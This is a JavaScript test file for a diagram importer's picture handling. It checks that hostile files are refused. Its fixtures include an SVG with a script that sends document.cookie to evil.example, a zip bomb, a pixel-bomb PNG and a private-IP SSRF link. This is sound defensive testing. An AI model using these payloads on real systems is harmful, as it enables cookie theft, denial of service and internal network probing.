// Pictures in an imported diagram (owner, 2026-11-30: "imports complete"): a draw.io image shape, an
// Excalidraw image, a tldraw image asset, a Visio media part, an XMind topic's image and a Miro image
// (scripts/miro-import.test.mjs) come in as photo notes where they were drawn, their size.
//   - Each is told by its first bytes (a PNG, JPEG, GIF or WebP), cleaned as a phone's photo is
//     (common/photo-clean.mjs: no metadata, at most 2560 pixels and 40 megapixels) and stored in the
//     one file store under the person's upload names, once however often the file uses it.
//   - An SVG (script and all), another kind of file, a picture too large, past 50 a file or 16 MB in
//     all, and a linked picture that is not https or not reachable through the SSRF-safe fetcher are
//     left out and named in the summary; the rest of the diagram still comes in.
//   - A zip bomb in a Visio file is refused before anything is unpacked or stored; a part larger than
//     a picture may be is passed over by its declared size.
//   - What an import stored is removed again when it is not saved, and released like any photo when
//     the slate or the note is deleted (common/upload-removal.mjs).
import assert from 'node:assert/strict'
import test from 'node:test'
import { readFileSync } from 'node:fs'
import { createRequire } from 'node:module'
import { deflateRawSync, deflateSync } from 'node:zlib'
import { createAppRegistry } from '../web/app/server/actions/index.mjs'
import { readDiagram } from '../web/app/server/diagram-import/index.mjs'
import { LEFT_OUT, PICTURE_LIMITS, pictureKind, pictureTaker, settlePictures } from '../web/app/server/diagram-import/pictures.mjs'
import { writeZip } from '../web/app/server/diagram-import/zip.mjs'
import { cleanPhoto, PhotoRefused } from '../web/app/server/common/photo-clean.mjs'
import { uploadKey } from '../web/app/server/common/upload-keys.mjs'
import { releasedUploadKeys, uploadKeysIn } from '../web/app/server/common/upload-removal.mjs'

const appRequire = createRequire(new URL('../web/app/package.json', import.meta.url))
const { applyPlanToJSON } = appRequire('slateboxjs/operations')
const sharp = appRequire('sharp')
const fixture = (name) => readFileSync(new URL(`./fixtures/diagram-import/pictures/${name}`, import.meta.url))
const FILES = 'https://files.slatebox.test'
// A person's id is 17 letters and digits, as the file store names their uploads.
const ANA = 'A1111111111111111'
const ana = { kind: 'person', userId: ANA, scopes: ['slates:write'] }

// ---- pictures made here --------------------------------------------------------------------------

const TABLE = Array.from({ length: 256 }, (_, n) => {
  let c = n
  for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1
  return c >>> 0
})
const crc = (buf) => {
  let c = 0xffffffff
  for (const b of buf) c = TABLE[(c ^ b) & 0xff] ^ (c >>> 8)
  return (c ^ 0xffffffff) >>> 0
}
const chunk = (type, data) => {
  const len = Buffer.alloc(4)
  len.writeUInt32BE(data.length)
  const body = Buffer.concat([Buffer.from(type, 'latin1'), data])
  const sum = Buffer.alloc(4)
  sum.writeUInt32BE(crc(body))
  return Buffer.concat([len, body, sum])
}
const PNG_HEAD = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])
const header = (width, height) => {
  const ihdr = Buffer.alloc(13)
  ihdr.writeUInt32BE(width, 0)
  ihdr.writeUInt32BE(height, 4)
  ihdr[8] = 8
  ihdr[9] = 2
  return ihdr
}
/** A real RGB PNG of one color. */
const png = (width, height, rgb = [200, 60, 60]) => {
  const rows = Buffer.alloc((width * 3 + 1) * height)
  for (let y = 0; y < height; y++) for (let x = 0; x < width; x++) rows.set(rgb, y * (width * 3 + 1) + 1 + x * 3)
  return Buffer.concat([PNG_HEAD, chunk('IHDR', header(width, height)), chunk('IDAT', deflateSync(rows)), chunk('IEND', Buffer.alloc(0))])
}
/** A small file whose PNG header claims a picture of width x height (a pixel bomb). */
const claimedPng = (width, height) => Buffer.concat([PNG_HEAD, chunk('IHDR', header(width, height)), chunk('IDAT', deflateSync(Buffer.alloc(64))), chunk('IEND', Buffer.alloc(0))])
// The smallest GIF there is.
const GIF = Buffer.from('R0lGODlhAQABAIAAAP///wAAACH5BAEAAAAALAAAAAABAAEAAAICRAEAOw==', 'base64')
const SCRIPTED_SVG = '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><script>fetch("https://evil.example/"+document.cookie)</script><rect width="10" height="10"/></svg>'

const drawio = (cells) => `<mxfile><diagram name="P"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="a" value="Keep" vertex="1" parent="1"><mxGeometry x="0" y="0" width="80" height="40"/></mxCell>${cells}</root></mxGraphModel></diagram></mxfile>`
const imageCell = (id, image, x = 200) => `<mxCell id="${id}" value="" style="shape=image;image=${image};" vertex="1" parent="1"><mxGeometry x="${x}" y="0" width="60" height="40"/></mxCell>`

// ---- the app's photo service and the import's world, over memory -------------------------------------

function photoService() {
  let n = 0
  const stored = new Map()
  const cleaned = []
  const removed = []
  return {
    stored,
    cleaned,
    removed,
    service: {
      clean: (bytes, options) => {
        cleaned.push(bytes)
        return cleanPhoto(bytes, options)
      },
      async store({ userId, bytes, type, ext, dryRun = false }) {
        const key = uploadKey(userId, `R${String(++n).padStart(16, '0')}`, ext)
        if (!dryRun) stored.set(key, { bytes, type })
        return { key, url: `${FILES}/${key}` }
      },
      async remove(key) {
        removed.push(key)
        stored.delete(key)
      },
    },
  }
}

function world({ fetchPicture, failCreate = false, clean } = {}) {
  const made = []
  const saves = []
  const photos = photoService()
  if (clean) Object.assign(photos.service, { clean, cleanPicture: clean })
  const fetched = []
  const slate = { _id: 'slate-1', shareId: 'board', userId: ANA, revision: 3, options: { name: 'Board' }, nodes: [] }
  const deps = {
    loadUser: async (id) => ({ _id: id, orgId: 'org' }),
    applySlateOperationPlanToJSON: applyPlanToJSON,
    generateShareId: async () => 'newshare',
    newId: () => 'slateid',
    appOrigin: () => 'https://app.example',
    photos: photos.service,
    fetchPicture: fetchPicture && (async (url, options) => {
      fetched.push({ url, options })
      return fetchPicture(url, options)
    }),
    saveCore: {
      create: async ({ row, source }) => {
        if (failCreate) throw new Error('the database went away')
        made.push({ row, source })
        return { revision: 1 }
      },
      save: async ({ build }) => {
        const { set } = await build(structuredClone(slate))
        saves.push(set)
        return { revision: slate.revision + 1 }
      },
    },
    resolveSlateForUser: async (shareId, userId) => (shareId === 'board' ? { slate, canEdit: userId === ANA } : null),
    operationRuns: { insertAsync: async () => {} },
  }
  return { registry: createAppRegistry({ deps }), made, saves, photos, fetched }
}
const importAs = (w, fileName, bytes, extra = {}) => w.registry.run(ana, 'slates.importDiagram', { fileName, data: Buffer.from(bytes).toString('base64'), ...extra })
const nodesOf = (w) => w.made.at(-1).row.nodes
const photoNotes = (nodes) => nodes.filter((n) => n.options.photo)
const byText = (nodes, text) => nodes.find((n) => n.options.text === text)?.options

// ---- the readers: where each format keeps its pictures -------------------------------------------------

test('every format\'s picture is read where it was drawn, its size, by its first bytes', () => {
  const team = fixture('team.png')
  for (const [name, format] of [['team.drawio', 'drawio'], ['team.excalidraw', 'excalidraw'], ['team.tldr', 'tldraw'], ['team.vsdx', 'visio']]) {
    const model = readDiagram(format, fixture(name))
    const pictures = model.notes.filter((note) => note.picture)
    assert.equal(pictures.length, 1, name)
    const [picture] = pictures
    assert.equal(picture.picture.kind, 'png', name)
    assert.ok(picture.picture.bytes.equals(team), `${name}: the bytes the file holds`)
    assert.equal(Math.round(picture.width), 96, name)
    assert.equal(Math.round(picture.height), 64, name)
    const box = model.notes.find((note) => note.text === 'Team')
    assert.equal(Math.round(picture.x - box.x), 200, `${name}: right of the box, as drawn`)
    assert.equal(Math.round(picture.y - box.y), -10, name)
    assert.deepEqual(model.warnings.filter((w) => /picture/.test(w)), [], name)
  }
  const map = readDiagram('xmind', fixture('team.xmind'))
  const topic = map.root.children.find((t) => t.text === 'Team')
  assert.ok(topic.children[0].picture.bytes.equals(team), 'an XMind topic\'s image is a leaf under it')
  assert.equal(pictureKind(GIF), 'gif')
  assert.equal(pictureKind(Buffer.from(SCRIPTED_SVG)), 'svg')
  assert.equal(pictureKind(Buffer.from('%PDF-1.7 not a picture')), null)
})

// ---- the action: photo notes on the slate --------------------------------------------------------------

test('draw.io, Excalidraw, tldraw, Visio and XMind pictures come in as photo notes, cleaned and stored once each', async () => {
  for (const name of ['team.drawio', 'team.excalidraw', 'team.tldr', 'team.vsdx', 'team.xmind']) {
    const w = world()
    const out = await importAs(w, name, fixture(name))
    assert.equal(out.status, 201, name)
    assert.equal(out.body.photos, 1, name)
    assert.match(out.body.message, /, 1 picture\.$/, name)
    assert.deepEqual(out.body.warnings.filter((x) => /picture/.test(x)), [], `${name}: nothing left out`)
    const nodes = nodesOf(w)
    const [photo] = photoNotes(nodes)
    assert.ok(photo, `${name}: a photo note`)
    const [key] = [...w.photos.stored.keys()]
    assert.equal(w.photos.stored.size, 1, name)
    assert.equal(photo.options.photo.url, `${FILES}/${key}`)
    assert.equal(photo.options.image, `${FILES}/${key}`)
    assert.deepEqual([photo.options.photo.width, photo.options.photo.height], [48, 32], `${name}: the picture's own pixels`)
    // Written again with no metadata: the stored copy is the cleaned one, never the file's bytes.
    assert.ok(!w.photos.stored.get(key).bytes.equals(fixture('team.png')))
    if (name !== 'team.xmind') {
      assert.deepEqual([Math.round(photo.options.width), Math.round(photo.options.height)], [96, 64], `${name}: the size it was drawn`)
      const box = byText(nodes, 'Team')
      assert.equal(Math.round(photo.options.xPos - box.xPos), 200, `${name}: where it was drawn`)
      const line = nodes.flatMap((n) => n.relationships?.associations || []).find((a) => a.childId === photo.options.id || a.parentId === photo.options.id)
      assert.ok(line, `${name}: the line to the picture is kept`)
    }
  }
})

test('the same picture used three times is stored once; preview stores nothing', async () => {
  const data = `data:image/png,${fixture('team.png').toString('base64')}`
  const file = drawio(imageCell('p1', data) + imageCell('p2', data, 300) + imageCell('p3', data, 400))
  const w = world()
  const out = await importAs(w, 'a.drawio', file)
  assert.equal(out.body.photos, 3)
  assert.equal(w.photos.stored.size, 1)
  assert.equal(w.photos.cleaned.length, 1, 'cleaned once')
  assert.equal(new Set(photoNotes(nodesOf(w)).map((n) => n.options.image)).size, 1)
  const preview = world()
  const seen = await importAs(preview, 'a.drawio', file, { mode: 'preview' })
  assert.equal(seen.body.photos, 3)
  assert.equal(preview.photos.stored.size, 0)
  assert.equal(preview.made.length, 0)
})

test('a picture added beside what a slate holds is part of that one save', async () => {
  const w = world()
  const out = await importAs(w, 'team.excalidraw', fixture('team.excalidraw'), { shareId: 'board' })
  assert.equal(out.status, 201)
  assert.equal(photoNotes(w.saves[0].nodes).length, 1)
})

// ---- hostile files ------------------------------------------------------------------------------------

test('an SVG (with a script in it) is never stored or drawn: left out and named', async () => {
  for (const svg of [`data:image/svg+xml;base64,${Buffer.from(SCRIPTED_SVG).toString('base64')}`, `data:image/svg+xml,${encodeURIComponent(SCRIPTED_SVG)}`, `data:image/png,${Buffer.from(SCRIPTED_SVG).toString('base64')}`]) {
    const w = world()
    const out = await importAs(w, 'a.drawio', drawio(imageCell('p', svg)))
    assert.equal(out.body.photos, 0)
    assert.equal(w.photos.cleaned.length, 0, 'never handed to sharp')
    assert.equal(w.photos.stored.size, 0)
    assert.ok(out.body.warnings.includes(LEFT_OUT.svg(1)), out.body.warnings.join(' | '))
    assert.doesNotMatch(JSON.stringify(nodesOf(w)), /script|evil\.example/)
    assert.ok(byText(nodesOf(w), 'Keep'), 'the rest of the diagram comes in')
  }
  // An Excalidraw file naming an SVG file is the same.
  const scene = { type: 'excalidraw', elements: [{ id: 'r', type: 'rectangle', x: 0, y: 0, width: 50, height: 50 }, { id: 'i', type: 'image', x: 100, y: 0, width: 50, height: 50, fileId: 'f' }], files: { f: { mimeType: 'image/svg+xml', dataURL: `data:image/svg+xml;base64,${Buffer.from(SCRIPTED_SVG).toString('base64')}` } } }
  const w = world()
  const out = await importAs(w, 'a.excalidraw', JSON.stringify(scene))
  assert.ok(out.body.warnings.includes(LEFT_OUT.svg(1)))
  assert.equal(w.photos.stored.size, 0)
})

test('a bad type: a file the address calls a PNG that is not a picture is left out; a GIF called a PNG comes in as the GIF it is', async () => {
  const pdf = Buffer.from('%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n')
  const w = world()
  const out = await importAs(w, 'a.drawio', drawio(imageCell('p', `data:image/png;base64,${pdf.toString('base64')}`) + imageCell('h', `data:text/html;base64,${Buffer.from('<html><body>hi there friend</body></html>').toString('base64')}`, 300) + imageCell('g', `data:image/png,${GIF.toString('base64')}`, 400)))
  assert.ok(out.body.warnings.includes(LEFT_OUT.kind(2)), out.body.warnings.join(' | '))
  assert.equal(out.body.photos, 1, 'the GIF, told by its bytes')
  const [stored] = [...w.photos.stored.values()]
  assert.notEqual(stored.type, 'image/gif', 'written again as a still PNG or JPEG')
  // A JPEG header on bytes that are not a picture: sharp cannot read it, so it is left out as damaged.
  const broken = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(40, 7)])
  const w2 = world()
  const out2 = await importAs(w2, 'a.drawio', drawio(imageCell('p', `data:image/jpeg,${broken.toString('base64')}`)))
  assert.ok(out2.body.warnings.includes(LEFT_OUT.unreadable(1)), out2.body.warnings.join(' | '))
  assert.equal(w2.photos.stored.size, 0)
})

test('a huge picture: past 40 megapixels or 8 MB, left out before it is decoded', async () => {
  const w = world()
  const out = await importAs(w, 'a.drawio', drawio(imageCell('p', `data:image/png,${claimedPng(50000, 50000).toString('base64')}`)))
  assert.ok(out.body.warnings.includes(LEFT_OUT.pixels(1)), out.body.warnings.join(' | '))
  assert.equal(w.photos.stored.size, 0)
  // A Visio media part declaring 9 MB is passed over by its declared size, never unpacked. (It packs
  // as loosely as a real picture does, so the zip's own guard against bombs lets it through.)
  const nine = Buffer.alloc(9 * 1024 * 1024)
  for (let at = 0; at < nine.length; at += 16) nine[at] = (at * 2654435761) >>> 24
  const parts = visioParts({ media: nine })
  const taker = pictureTaker()
  let opened = false
  const part = Object.assign(() => { opened = true; return nine }, { size: nine.length })
  assert.deepEqual(taker.take({ part }), { missing: 'large' })
  assert.equal(opened, false)
  const out2 = await importAs(world(), 'a.vsdx', writeZip(parts))
  assert.ok(out2.body.warnings.includes(LEFT_OUT.large(1)), out2.body.warnings.join(' | '))
  assert.ok(out2.body.notes >= 1, 'the rest of the drawing comes in')
})

// A Visio file holding one box and one picture (visio/media/image1.<ext>).
function visioParts({ media, ext = 'png' }) {
  const cell = (n, v) => `<Cell N="${n}" V="${v}"/>`
  return [
    { name: 'visio/pages/page1.xml', data: `<PageContents xmlns:r="r"><Shapes><Shape ID="1">${cell('PinX', 1)}${cell('PinY', 1)}${cell('Width', 1)}${cell('Height', 0.5)}<Text>Box</Text></Shape><Shape ID="2" Type="Foreign">${cell('PinX', 3)}${cell('PinY', 1)}${cell('Width', 1)}${cell('Height', 1)}<ForeignData ForeignType="Bitmap"><Rel r:id="rId1"/></ForeignData></Shape></Shapes></PageContents>` },
    { name: 'visio/pages/_rels/page1.xml.rels', data: `<Relationships><Relationship Id="rId1" Target="../media/image1.${ext}"/></Relationships>` },
    { name: `visio/media/image1.${ext}`, data: media },
  ]
}

// A zip whose one part claims `declared` bytes and holds deflated `actual`.
function zipWith(entries) {
  const locals = []
  const centrals = []
  let offset = 0
  for (const { name, data, declared } of entries) {
    const packed = deflateRawSync(data)
    const nameBytes = Buffer.from(name)
    const local = Buffer.alloc(30)
    local.writeUInt32LE(0x04034b50, 0)
    local.writeUInt16LE(8, 8)
    local.writeUInt32LE(packed.length, 18)
    local.writeUInt32LE(declared ?? data.length, 22)
    local.writeUInt16LE(nameBytes.length, 26)
    locals.push(local, nameBytes, packed)
    const central = Buffer.alloc(46)
    central.writeUInt32LE(0x02014b50, 0)
    central.writeUInt16LE(8, 10)
    central.writeUInt32LE(packed.length, 20)
    central.writeUInt32LE(declared ?? data.length, 24)
    central.writeUInt16LE(nameBytes.length, 28)
    central.writeUInt32LE(offset, 42)
    centrals.push(central, nameBytes)
    offset += 30 + nameBytes.length + packed.length
  }
  const dir = Buffer.concat(centrals)
  const end = Buffer.alloc(22)
  end.writeUInt32LE(0x06054b50, 0)
  end.writeUInt16LE(entries.length, 8)
  end.writeUInt16LE(entries.length, 10)
  end.writeUInt32LE(dir.length, 12)
  end.writeUInt32LE(offset, 16)
  return Buffer.concat([...locals, dir, end])
}

test('a zip bomb in Visio media is refused before anything is unpacked or stored; a part that lies about its size is left out', async () => {
  // 30 MB of one byte packs to a few KB: far tighter than any real picture packs.
  const bomb = zipWith(visioParts({ media: Buffer.alloc(30 * 1024 * 1024, 0) }))
  assert.ok(bomb.length < 100 * 1024)
  const w = world()
  await assert.rejects(importAs(w, 'a.vsdx', bomb), (error) => error.status === 422 && /packed too tightly/.test(error.message))
  assert.equal(w.photos.cleaned.length, 0)
  assert.equal(w.photos.stored.size, 0)
  assert.equal(w.made.length, 0)
  // A part declaring 1 KB that unpacks to more: never unpacked past its 1 KB, left out as damaged.
  const [page, rels, media] = visioParts({ media: Buffer.alloc(150 * 1024, 0x55) })
  const liar = zipWith([page, rels, { ...media, declared: 1024 }])
  const w2 = world()
  const out = await importAs(w2, 'a.vsdx', liar)
  assert.ok(out.body.warnings.includes(LEFT_OUT.unreadable(1)), out.body.warnings.join(' | '))
  assert.equal(w2.photos.stored.size, 0)
  assert.equal(out.body.notes, 1)
})

test('too many pictures: the first 50 come in, the rest are left out and counted; 16 MB of pictures at most', async () => {
  const cells = Array.from({ length: 55 }, (_, k) => imageCell(`p${k}`, `data:image/png,${png(4, 4, [k, 255 - k, 7]).toString('base64')}`, 200 + k * 70)).join('')
  const w = world()
  const out = await importAs(w, 'a.drawio', drawio(cells))
  assert.equal(out.body.photos, PICTURE_LIMITS.count)
  assert.equal(w.photos.stored.size, 50)
  assert.ok(out.body.warnings.includes(LEFT_OUT.count(5)), out.body.warnings.join(' | '))
  // The bytes cap: pictures past it are left out, as their own reason.
  const taker = pictureTaker({ ...PICTURE_LIMITS, totalBytes: 100 })
  assert.equal(taker.take({ bytes: png(4, 4, [1, 2, 3]) }).kind, 'png')
  assert.deepEqual(taker.take({ bytes: png(4, 4, [4, 5, 6]) }), { missing: 'total' })
  assert.deepEqual(taker.warnings(), [LEFT_OUT.total(1)])
})

// ---- linked pictures ---------------------------------------------------------------------------------

test('a linked picture is fetched only through the SSRF-safe fetcher, https only; one it cannot fetch is left out and named', async () => {
  const team = fixture('team.png')
  const w = world({ fetchPicture: async (url) => {
    if (url === 'https://pictures.example/team.png') return { bytes: team, contentType: 'image/png' }
    throw new Error('That address is not public.')
  } })
  const file = drawio(
    imageCell('ok', 'https://pictures.example/team.png') +
    imageCell('private', 'https://10.0.0.5/admin.png', 300) +
    imageCell('plain', 'http://pictures.example/team.png', 400) +
    imageCell('lib', 'img/lib/azure2/compute/VM.svg', 500),
  )
  const out = await importAs(w, 'a.drawio', file)
  assert.equal(out.body.photos, 1)
  assert.deepEqual(w.fetched.map((f) => f.url), ['https://pictures.example/team.png', 'https://10.0.0.5/admin.png'], 'only https, and only through the fetcher')
  assert.ok(w.fetched.every((f) => f.options.maxBytes === PICTURE_LIMITS.bytes))
  for (const warning of [LEFT_OUT.linkFailed(1), LEFT_OUT.linkHttp(1), LEFT_OUT.linkLocal(1)]) assert.ok(out.body.warnings.includes(warning), `${warning} in ${out.body.warnings.join(' | ')}`)
  // Without a fetcher (a server that has none), nothing is fetched and the picture is named.
  const quiet = world()
  const left = await importAs(quiet, 'a.drawio', drawio(imageCell('ok', 'https://pictures.example/team.png')))
  assert.ok(left.body.warnings.includes(LEFT_OUT.linkFailed(1)))
  // The app's own fetcher is the SSRF-safe one (common/safe-fetch.mjs), for imports and Miro alike.
  const mount = readFileSync(new URL('../web/app/server/actions/mount.js', import.meta.url), 'utf8')
  assert.match(mount, /fetchPicture: \(url, \{ maxBytes, timeoutMs \}\) => fetchPublicImage\(url,/)
  assert.match(mount, /import \{ fetchPublicImage \} from '\.\.\/common\/safe-fetch\.mjs'/)
  // ...and each picture is cleaned as a phone's photo is, a GIF's first frame too.
  // Restated (2026-12-21): the one photo store moved from actions/mount.js to server/photos/store.js.
  assert.match(mount, /photos: photoStore,/)
  assert.match(readFileSync(new URL('../web/app/server/photos/store.js', import.meta.url), 'utf8'), /cleanPicture: \(bytes, \{ who \} = \{\}\) => cleanPhoto\(bytes, \{ kinds: PICTURE_KINDS, who \}\)/)
})

// ---- what is stored is removed when nothing uses it ----------------------------------------------------

test('an import that is not saved removes what it stored', async () => {
  const w = world({ failCreate: true })
  await assert.rejects(importAs(w, 'team.drawio', fixture('team.drawio')))
  assert.equal(w.photos.removed.length, 1)
  assert.equal(w.photos.stored.size, 0)
})

test('a picture that must wait too long, or whose reading went wrong, says to try again; the import is not made without it', async () => {
  for (const [code, message] of [['busy', 'Too many photos are being added right now. Try again shortly.'], ['not_read', "That didn't work this time. Try again."]]) {
    const asked = []
    const w = world({ clean: async (_bytes, { who }) => { asked.push(who); throw new PhotoRefused(503, code, message) } })
    await assert.rejects(importAs(w, 'team.drawio', fixture('team.drawio')), { status: 503, code, message })
    assert.deepEqual([asked, w.made.length, w.photos.stored.size], [[ANA], 0, 0])
  }
})

test('an imported photo is released with its note and with its slate (the upload-removal hooks)', async () => {
  const w = world()
  await importAs(w, 'team.drawio', fixture('team.drawio'))
  const [key] = [...w.photos.stored.keys()]
  const { row } = w.made[0]
  // Slate deletion releases every upload key the slate names (upload-removal.js releaseUploadsOfSlates).
  assert.ok(uploadKeysIn(row).has(key))
  // Deleting the note (a save without it) releases its file (slate-save-core onReleased).
  const without = row.nodes.filter((n) => !n.options.photo)
  assert.deepEqual(releasedUploadKeys({ nodes: row.nodes }, { nodes: without }), [key])
  // A suggestion naming it (an agent's copy of the note) is read the same way when it is discarded or expires.
  assert.ok(uploadKeysIn([{ kind: 'add', node: row.nodes.find((n) => n.options.photo) }]).has(key))
})

test('settlePictures without a file store names every picture and stores nothing', async () => {
  const model = readDiagram('drawio', fixture('team.drawio'))
  const settled = await settlePictures(model, { photos: null, userId: ANA })
  assert.deepEqual(settled.warnings, [LEFT_OUT.noStore(1)])
  assert.deepEqual(settled.stored, [])
  assert.ok((await sharp(fixture('team.png')).metadata()).width === 48)
})
